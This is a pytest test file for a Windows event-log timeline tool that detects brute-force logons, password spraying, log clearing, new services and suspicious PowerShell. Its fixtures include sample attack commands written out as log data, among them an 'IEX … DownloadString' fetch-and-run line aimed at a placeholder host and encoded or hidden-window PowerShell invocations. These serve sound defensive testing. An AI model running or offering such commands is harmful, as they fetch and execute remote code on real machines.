"""Tests for winlog_timeline.timeline."""

from __future__ import annotations

import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import pytest

from winlog_timeline.timeline import (
    Event,
    InputError,
    Options,
    analyze_files,
    detect_findings,
    event_from_record,
    format_timestamp,
    load_events,
    load_records,
    parse_timestamp,
    timeline_entry,
)


def rec(event_id: int = 4625, ts: str = "2026-12-15T21:00:00Z", **extra: Any) -> dict[str, Any]:
    record: dict[str, Any] = {"TimeCreated": ts, "EventID": event_id}
    record.update(extra)
    return record


def make_event(event_id: int = 4625, ts: str = "2026-12-15T21:00:00Z", **extra: Any) -> Event:
    event = event_from_record(rec(event_id, ts, **extra))
    assert event is not None
    return event


def rules(findings: list[dict[str, Any]]) -> list[str]:
    return [finding["rule"] for finding in findings]


def test_parse_timestamp_variants() -> None:
    expected = datetime(2025, 12, 15, 21, 0, tzinfo=timezone.utc)
    assert parse_timestamp("2026-12-15T21:00:00Z") == datetime(
        2026, 12, 15, 21, 0, tzinfo=timezone.utc
    )
    assert parse_timestamp("2026-12-15 21:00:00.5") == datetime(
        2026, 12, 15, 21, 0, 0, 500000, tzinfo=timezone.utc
    )
    assert parse_timestamp("2026-12-15T23:00:00+02:00") == datetime(
        2026, 12, 15, 21, 0, tzinfo=timezone.utc
    )
    assert parse_timestamp("2026-12-15T16:00:00-0500") == datetime(
        2026, 12, 15, 21, 0, tzinfo=timezone.utc
    )
    assert parse_timestamp(1765832400) == expected
    assert parse_timestamp(1765832400000) == expected
    assert parse_timestamp(1765832400.5) == datetime(
        2025, 12, 15, 21, 0, 0, 500000, tzinfo=timezone.utc
    )
    assert parse_timestamp("/Date(1765832400000)/") == expected
    assert parse_timestamp("\\/Date(1765832400000+0000)\\/") == expected
    assert parse_timestamp("1765832400") == expected
    for bad in (
        None,
        True,
        [],
        "",
        "garbage",
        "nan",
        "2026-13-01T00:00:00Z",
        "2026-12-15T21:00:00+2500",
        "2026-12-15T21:00:00+02:60",
        "/Date(abc)/",
        "/Date(999999999999999999999999)/",
        1e30,
        float("nan"),
    ):
        assert parse_timestamp(bad) is None, bad


def test_format_timestamp() -> None:
    moment = datetime(2026, 12, 15, 21, 0, 0, 123456, tzinfo=timezone.utc)
    assert format_timestamp(moment) == "2026-12-15T21:00:00.123Z"


def test_event_from_flat_record() -> None:
    event = make_event(
        4625,
        "2026-12-15T21:00:00Z",
        Computer="DC01",
        TargetUserName="admin",
        IpAddress="203.0.113.5",
        LogonType="3",
        CommandLine="cmd.exe",
        ServiceName="svc",
        Message="failed",
    )
    assert event.timestamp == datetime(2026, 12, 15, 21, 0, tzinfo=timezone.utc)
    assert event.event_id == 4625
    assert event.host == "DC01"
    assert event.user == "admin"
    assert event.target_user == "admin"
    assert event.source_ip == "203.0.113.5"
    assert event.logon_type == 3
    assert event.command_line == "cmd.exe"
    assert event.service_name == "svc"
    assert event.message == "failed"
    assert event_from_record(rec(ts="bad")) is None
    assert event_from_record({"TimeCreated": "2026-12-15T21:00:00Z"}) is None
    assert event_from_record(rec(event_id="oops")) is None
    assert event_from_record({"EventID": 4625, "TimeCreated": "2026-12-15T21:00:00Z"}).host is None


def test_event_from_nested_record() -> None:
    record = {
        "Event": {
            "System": {
                "EventID": {"#text": 4625},
                "Computer": "DC01",
                "TimeCreated": {"@SystemTime": "2026-12-15T21:00:00Z"},
            },
            "EventData": {
                "TargetUserName": "admin",
                "IpAddress": "203.0.113.5",
                "LogonType": 3,
            },
        }
    }
    event = event_from_record(record)
    assert event is not None
    assert event.event_id == 4625
    assert event.host == "DC01"
    assert event.user == "admin"
    assert event.source_ip == "203.0.113.5"
    assert event.logon_type == 3
    assert event.timestamp == datetime(2026, 12, 15, 21, 0, tzinfo=timezone.utc)


def test_event_from_nested_list_eventdata() -> None:
    record = {
        "Event": {
            "System": {"EventID": 7045, "Computer": "DC01"},
            "EventData": [
                {"@Name": "ServiceName", "#text": "EvilSvc"},
                {"@Name": "ImagePath", "value": "C:\\svc.exe"},
                {"#text": "orphan"},
                "not-a-dict",
            ],
            "TimeCreated": "2026-12-15T21:00:00Z",
        }
    }
    event = event_from_record(record)
    assert event is not None
    assert event.service_name == "EvilSvc"
    assert event.host == "DC01"
    assert event.event_id == 7045


def test_event_data_other_shapes() -> None:
    assert (
        event_from_record(
            {"TimeCreated": "2026-12-15T21:00:00Z", "EventID": 1, "EventData": "weird"}
        )
        is not None
    )
    assert (
        event_from_record({"TimeCreated": "2026-12-15T21:00:00Z", "EventID": 1, "EventData": 123})
        is not None
    )
    event = event_from_record(
        {"Event": "not-a-dict", "TimeCreated": "2026-12-15T21:00:00Z", "EventID": 4625}
    )
    assert event is not None and event.event_id == 4625


def test_load_records_json_shapes(tmp_path: Path) -> None:
    events = [
        rec(4625, TargetUserName="admin", IpAddress="203.0.113.5"),
        42,
        rec(ts="bad"),
        {"TimeCreated": "2026-12-15T21:01:00Z", "EventID": "bad"},
    ]
    path = tmp_path / "events.json"
    path.write_text(json.dumps(events), encoding="utf-8")
    loaded, total = load_records(path)
    assert total == 4
    assert len(loaded) == 3
    loaded_events, total, skipped = load_events(path)
    assert total == 4
    assert skipped == 3
    assert len(loaded_events) == 1
    assert loaded_events[0].event_id == 4625

    wrapped = tmp_path / "wrapped.json"
    wrapped.write_text(json.dumps({"Events": events}), encoding="utf-8")
    _, wrapped_total = load_records(wrapped)
    assert wrapped_total == 4

    single = tmp_path / "single.json"
    single.write_text(json.dumps(rec(4624, TargetUserName="alice")), encoding="utf-8")
    single_records, single_total = load_records(single)
    assert single_total == 1
    assert event_from_record(single_records[0]).event_id == 4624  # type: ignore[union-attr]

    empty = tmp_path / "empty.json"
    empty.write_text("   \n", encoding="utf-8")
    assert load_records(empty) == ([], 0)


def test_load_records_errors(tmp_path: Path) -> None:
    with pytest.raises(InputError, match="cannot read"):
        load_records(tmp_path / "missing.json")
    bad_json = tmp_path / "bad.json"
    bad_json.write_text("{not json", encoding="utf-8")
    with pytest.raises(InputError, match="invalid JSON"):
        load_records(bad_json)
    scalar = tmp_path / "scalar.json"
    scalar.write_text('"hello"', encoding="utf-8")
    with pytest.raises(InputError, match="unsupported JSON event export shape"):
        load_records(scalar)
    no_header = tmp_path / "noheader.csv"
    no_header.write_text(",,\n", encoding="utf-8")
    with pytest.raises(InputError, match="no header row"):
        load_records(no_header)


def test_load_records_csv(tmp_path: Path) -> None:
    csv_text = (
        "\ufeff#TYPE Selected.Microsoft.Management.Infrastructure.CimInstance\n"
        "TimeCreated,EventID,Computer,TargetUserName,IpAddress,LogonType,CommandLine\n"
        "2026-12-15T21:00:00Z,4625,DC01,admin,203.0.113.5,3,\n"
        "2026-12-15T21:01:00Z,4624,DC01,admin,203.0.113.5,3,powershell.exe -enc SQBFAFgA\n"
        ",,,,,\n"
        "bad-time,4625,DC01,admin,203.0.113.5,3,\n"
    )
    path = tmp_path / "events.csv"
    path.write_text(csv_text, encoding="utf-8")
    events, total, skipped = load_events(path)
    assert total == 3
    assert skipped == 1
    assert len(events) == 2
    failed, success = events
    assert failed.event_id == 4625
    assert failed.host == "DC01"
    assert failed.user == "admin"
    assert failed.source_ip == "203.0.113.5"
    assert failed.logon_type == 3
    assert failed.command_line is None
    assert success.command_line == "powershell.exe -enc SQBFAFgA"


def test_timeline_entry_and_summary() -> None:
    event = make_event(
        4625,
        "2026-12-15T21:00:00Z",
        Computer="DC01",
        TargetUserName="admin",
        IpAddress="203.0.113.5",
        LogonType=3,
    )
    entry = timeline_entry(event)
    assert entry == {
        "timestamp": "2026-12-15T21:00:00.000Z",
        "host": "DC01",
        "event_id": 4625,
        "event": "failed logon",
        "user": "admin",
        "source_ip": "203.0.113.5",
        "summary": "failed logon user=admin src=203.0.113.5 logon_type=3",
    }
    long_command = "powershell.exe " + "A" * 100
    entry = timeline_entry(make_event(9999, CommandLine=long_command, ServiceName="svc"))
    assert entry["event"] == "event 9999"
    assert entry["summary"].startswith("event 9999 service=svc cmd=powershell.exe ")
    assert entry["summary"].endswith("...")
    assert len(entry["summary"].split("cmd=")[1]) == 80


def test_failed_logon_burst() -> None:
    base = "2026-12-15T21:{:02d}:00Z"
    events = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 3, 6, 9, 15)
    ]
    findings = detect_findings(events, Options())
    burst = [finding for finding in findings if finding["rule"] == "failed_logon_burst"]
    assert len(burst) == 1
    assert burst[0]["severity"] == "high"
    assert burst[0]["count"] == 5
    assert burst[0]["source_ip"] == "203.0.113.5"
    assert burst[0]["hosts"] == []
    assert burst[0]["first_seen"] == "2026-12-15T21:00:00.000Z"
    assert burst[0]["last_seen"] == "2026-12-15T21:15:00.000Z"
    assert burst[0]["detail"] == "5 failed logons from 203.0.113.5 within 15 minutes"

    closed = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 4, 8, 12, 16)
    ]
    assert "failed_logon_burst" not in rules(detect_findings(closed, Options()))
    few = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 1, 2, 3)
    ]
    assert "failed_logon_burst" not in rules(detect_findings(few, Options()))
    assert "failed_logon_burst" in rules(detect_findings(few, Options(fail_threshold=4)))
    hosts = [
        make_event(
            4625,
            base.format(minute),
            TargetUserName="admin",
            IpAddress="203.0.113.5",
            Computer="DC01" if minute % 2 == 0 else "DC02",
        )
        for minute in range(5)
    ]
    burst = [f for f in detect_findings(hosts, Options()) if f["rule"] == "failed_logon_burst"]
    assert burst[0]["hosts"] == ["DC01", "DC02"]


def test_password_spray() -> None:
    base = "2026-12-15T21:{:02d}:00Z"
    events = [
        make_event(4625, base.format(minute), TargetUserName=user, IpAddress="203.0.113.9")
        for minute, user in enumerate(["alice", "bob", "carol", "dave"])
    ]
    findings = detect_findings(events, Options())
    assert rules(findings) == ["password_spray"]
    spray = findings[0]
    assert spray["severity"] == "high"
    assert spray["users"] == ["alice", "bob", "carol", "dave"]
    assert spray["distinct_users"] == 4
    assert spray["failures"] == 4
    assert spray["source_ip"] == "203.0.113.9"
    assert spray["first_seen"] == "2026-12-15T21:00:00.000Z"
    assert spray["last_seen"] == "2026-12-15T21:03:00.000Z"

    repeated = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.9")
        for minute in range(5)
    ]
    findings = detect_findings(repeated, Options())
    assert rules(findings) == ["failed_logon_burst"]
    mixed = [
        make_event(4625, base.format(0), TargetUserName="alice", IpAddress="203.0.113.9"),
        make_event(4625, base.format(1), TargetUserName="bob", IpAddress="203.0.113.9"),
        make_event(4625, base.format(2), TargetUserName="carol", IpAddress="203.0.113.9"),
        make_event(4625, base.format(3), TargetUserName="carol", IpAddress="203.0.113.9"),
        make_event(4625, base.format(4), TargetUserName="carol", IpAddress="203.0.113.9"),
    ]
    assert rules(detect_findings(mixed, Options())) == ["failed_logon_burst"]


def test_bruteforce_then_success() -> None:
    base = "2026-12-15T21:{:02d}:00Z"
    events = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 1, 2)
    ] + [
        make_event(
            4624, base.format(3), TargetUserName="admin", IpAddress="203.0.113.5", Computer="DC01"
        )
    ]
    findings = detect_findings(events, Options())
    assert rules(findings) == ["bruteforce_then_success"]
    brute = findings[0]
    assert brute["severity"] == "high"
    assert brute["source_ip"] == "203.0.113.5"
    assert brute["failures"] == 3
    assert brute["user"] == "admin"
    assert brute["host"] == "DC01"
    assert brute["first_seen"] == "2026-12-15T21:00:00.000Z"
    assert brute["last_seen"] == "2026-12-15T21:03:00.000Z"
    assert brute["detail"] == (
        "3 failed logons from 203.0.113.5 before a successful logon within 15 minutes for admin"
    )

    outside = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 1)
    ] + [
        make_event(4625, "2026-12-15T20:30:00Z", TargetUserName="admin", IpAddress="203.0.113.5"),
        make_event(4624, base.format(3), TargetUserName="admin", IpAddress="203.0.113.5"),
    ]
    assert "bruteforce_then_success" not in rules(detect_findings(outside, Options()))
    reversed_events = [
        make_event(4624, base.format(0), TargetUserName="admin", IpAddress="203.0.113.5"),
    ] + [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (1, 2, 3)
    ]
    assert "bruteforce_then_success" not in rules(detect_findings(reversed_events, Options()))
    other_ip = [
        make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        for minute in (0, 1, 2)
    ] + [make_event(4624, base.format(3), TargetUserName="admin", IpAddress="198.51.100.1")]
    assert "bruteforce_then_success" not in rules(detect_findings(other_ip, Options()))


def test_account_created_then_logon() -> None:
    events = [
        make_event(4720, "2026-12-15T21:00:00Z", TargetUserName="svc-new", Computer="DC01"),
        make_event(4624, "2026-12-15T21:05:00Z", TargetUserName="SVC-NEW", Computer="DC02"),
        make_event(4720, "2026-12-15T21:00:00Z", TargetUserName="orphan"),
        make_event(4720, "2026-12-15T21:00:00Z"),
    ]
    findings = detect_findings(events, Options())
    assert rules(findings) == ["account_created_then_logon"]
    finding = findings[0]
    assert finding["user"] == "svc-new"
    assert finding["host"] == "DC02"
    assert finding["created_host"] == "DC01"
    assert finding["first_seen"] == "2026-12-15T21:00:00.000Z"
    assert finding["last_seen"] == "2026-12-15T21:05:00.000Z"

    late = [
        make_event(4720, "2026-12-15T21:00:00Z", TargetUserName="svc-new"),
        make_event(4624, "2026-12-15T21:20:00Z", TargetUserName="svc-new"),
    ]
    assert detect_findings(late, Options()) == []
    other_user = [
        make_event(4720, "2026-12-15T21:00:00Z", TargetUserName="svc-new"),
        make_event(4624, "2026-12-15T21:01:00Z", TargetUserName="alice"),
    ]
    assert detect_findings(other_user, Options()) == []


def test_log_cleared_powershell_and_service() -> None:
    events = [
        make_event(1102, "2026-12-15T21:00:00Z", Computer="DC01", TargetUserName="admin"),
        make_event(104, "2026-12-15T21:01:00Z", Computer="WS01"),
        make_event(
            4688,
            "2026-12-15T21:02:00Z",
            Computer="WS01",
            CommandLine="powershell.exe -NoP -EncodedCommand SQBFAFgA",
            TargetUserName="alice",
        ),
        make_event(
            4104,
            "2026-12-15T21:03:00Z",
            Computer="WS01",
            Message="IEX (New-Object Net.WebClient).DownloadString('http://x')",
        ),
        make_event(4688, "2026-12-15T21:04:00Z", CommandLine="cmd.exe /c whoami"),
        make_event(4688, "2026-12-15T21:05:00Z", CommandLine="powershell -WindowStyle Hidden"),
        make_event(
            4688, "2026-12-15T21:06:00Z", CommandLine="powershell -enc AAA -FromBase64String"
        ),
        make_event(4688, "2026-12-15T21:07:00Z"),
        make_event(4625, "2026-12-15T21:08:00Z", CommandLine="powershell -enc AAA"),
        make_event(7045, "2026-12-15T21:09:00Z", ServiceName="EvilSvc", Computer="DC01"),
        make_event(7045, "2026-12-15T21:10:00Z"),
    ]
    findings = detect_findings(events, Options(fail_threshold=99, spray_threshold=99))
    assert rules(findings) == [
        "log_cleared",
        "log_cleared",
        "suspicious_powershell",
        "suspicious_powershell",
        "suspicious_powershell",
        "suspicious_powershell",
        "service_installed",
        "service_installed",
    ]
    cleared = findings[0]
    assert cleared["detail"] == "Security log cleared on DC01 (event 1102)"
    assert cleared["severity"] == "high"
    assert cleared["host"] == "DC01"
    assert cleared["event_id"] == 1102
    assert cleared["user"] == "admin"
    assert findings[1]["detail"] == "System log cleared on WS01 (event 104)"
    indicators = [f["indicator"] for f in findings if f["rule"] == "suspicious_powershell"]
    assert indicators == [
        "-EncodedCommand",
        "Invoke-Expression",
        "hidden window",
        "-EncodedCommand",
    ]
    service = findings[-2]
    assert service["severity"] == "medium"
    assert service["detail"] == "service EvilSvc installed on DC01"
    assert service["service"] == "EvilSvc"
    assert findings[-1]["detail"] == "service unknown installed on unknown host"
    assert findings[-1]["service"] is None


def test_powershell_from_message_and_sorted_findings() -> None:
    events = [
        make_event(4688, "2026-12-15T21:00:00Z", Message="powershell FromBase64String AAA"),
        make_event(7045, "2026-12-15T21:00:00Z", ServiceName="Svc"),
        make_event(1102, "2026-12-15T20:00:00Z"),
    ]
    findings = detect_findings(events, Options())
    assert rules(findings) == ["log_cleared", "service_installed", "suspicious_powershell"]
    keys = [(f["first_seen"], f["rule"], f["last_seen"]) for f in findings]
    assert keys == sorted(keys)
    powershell = findings[-1]
    assert powershell["indicator"] == "FromBase64String"
    assert powershell["detail"] == "PowerShell command matched FromBase64String: FromBase64String"


def test_detect_findings_multiple_ips_sorted() -> None:
    base = "2026-12-15T21:{:02d}:00Z"
    events: list[Event] = []
    for minute in range(5):
        events.append(
            make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="198.51.100.2")
        )
        events.append(
            make_event(4625, base.format(minute), TargetUserName="admin", IpAddress="203.0.113.5")
        )
    findings = detect_findings(events, Options())
    assert [f["source_ip"] for f in findings] == ["198.51.100.2", "203.0.113.5"]


def test_analyze_files_and_options(tmp_path: Path) -> None:
    base = "2026-12-15T21:{:02d}:00Z"
    events: list[dict[str, Any]] = [
        {
            "TimeCreated": base.format(minute),
            "EventID": 4625,
            "Computer": "DC01",
            "TargetUserName": "admin",
            "IpAddress": "203.0.113.5",
        }
        for minute in (4, 0, 2, 1, 3)
    ]
    events.append(
        {
            "TimeCreated": base.format(5),
            "EventID": 4624,
            "Computer": "DC01",
            "TargetUserName": "admin",
            "IpAddress": "203.0.113.5",
        }
    )
    events.append({"TimeCreated": "bad", "EventID": 4625})
    path = tmp_path / "events.json"
    path.write_text(json.dumps(events), encoding="utf-8")
    report = analyze_files([path])
    assert report["tool"] == "winlog-timeline"
    assert report["version"] == "0.1.0"
    assert report["inputs"] == [str(path)]
    assert report["options"] == {
        "window_minutes": 15,
        "fail_threshold": 5,
        "brute_threshold": 3,
        "spray_threshold": 4,
    }
    assert report["summary"]["records_total"] == 7
    assert report["summary"]["events"] == 6
    assert report["summary"]["skipped"] == 1
    assert report["summary"]["findings"] == 2
    assert report["summary"]["by_severity"] == {"high": 2, "medium": 0, "low": 0}
    assert report["summary"]["by_rule"] == {
        "bruteforce_then_success": 1,
        "failed_logon_burst": 1,
    }
    assert report["summary"]["first_event"] == "2026-12-15T21:00:00.000Z"
    assert report["summary"]["last_event"] == "2026-12-15T21:05:00.000Z"
    timestamps = [entry["timestamp"] for entry in report["timeline"]]
    assert timestamps == sorted(timestamps)
    assert rules(report["findings"]) == ["bruteforce_then_success", "failed_logon_burst"]

    strict = analyze_files(
        [path],
        Options(window_minutes=5, fail_threshold=6, brute_threshold=6, spray_threshold=6),
    )
    assert strict["findings"] == []
    assert strict["options"]["window_minutes"] == 5

    empty = tmp_path / "empty.json"
    empty.write_text("[]", encoding="utf-8")
    report = analyze_files([empty])
    assert report["timeline"] == []
    assert report["summary"]["first_event"] is None
    assert report["summary"]["last_event"] is None


def test_analyze_files_errors(tmp_path: Path) -> None:
    with pytest.raises(InputError, match="no input files"):
        analyze_files([])
    with pytest.raises(InputError, match="window-minutes"):
        analyze_files([tmp_path / "x.json"], Options(window_minutes=0))
    with pytest.raises(InputError, match="fail-threshold"):
        analyze_files([tmp_path / "x.json"], Options(fail_threshold=0))
    with pytest.raises(InputError, match="brute-threshold"):
        analyze_files([tmp_path / "x.json"], Options(brute_threshold=0))
    with pytest.raises(InputError, match="spray-threshold"):
        analyze_files([tmp_path / "x.json"], Options(spray_threshold=0))
    with pytest.raises(InputError, match="cannot read"):
        analyze_files([tmp_path / "missing.json"])
